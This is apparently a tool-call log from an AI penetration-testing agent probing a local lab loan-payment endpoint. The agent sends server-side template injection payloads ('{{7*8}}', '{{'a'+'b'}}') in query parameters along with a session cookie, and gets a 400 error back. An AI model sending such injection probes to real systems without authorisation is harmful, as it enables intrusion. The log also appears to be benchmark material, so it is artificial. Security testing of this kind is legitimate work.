# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-2
- **Identifier**: probe_total_payments_other_par
- **Call ID**: 3JXaU4KVVtpaRm31UGWKg4l4iVd

## Parameters

Parameter generation took **8.52s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "probe_total_payments_other_params",
  "params": {
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aq5SOw.d6Ig6TnaQG8eioiS2MTz4ZV6VBc",
    "https": "auto",
    "method": "GET",
    "query-params": "principal=10000&payment={{7*8}}&term={{'a'+'b'}}",
    "redirect-times": 0,
    "show-request": "yes",
    "timeout": 10,
    "url": "http://127.0.0.1:32785/total_loan_payments"
  },
  "call_expectations": "~3s, expect 56 in monthly_payment field and ab in loan_term_amount if those params are also vulnerable"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aq5SOw.d6Ig6TnaQG8eioiS2MTz4ZV6VBc'
https: auto
method: GET
query-params: principal=10000&payment={{7*8}}&term={{'a'+'b'}}
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32785/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32785/total_loan_payments)
[info] request packet (337 bytes):
GET /total_loan_payments?principal=10000&payment=%7B%7B7%2A8%7D%7D&term=%7B%7B%27a%27%2B%27b%27%7D%7D HTTP/1.1
Host: 127.0.0.1:32785
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aq5SOw.d6Ig6TnaQG8eioiS2MTz4ZV6VBc


[info] remote 127.0.0.1:32785 is open
[info] dns: 85ns, connect: 281.656µs, server: 1.629836ms, total: 2.894059ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 45)
[info] request packet [size:337] saved to /home/djx/yakit-projects/temp/http-request-390273682.txt
[info] response packet [size:299] saved to /home/djx/yakit-projects/temp/http-response-753581692.txt
[info] response packet (299 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 09:24:55 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 45

Missing principal, payment or term parameters
``````````

## STDERR

(empty)
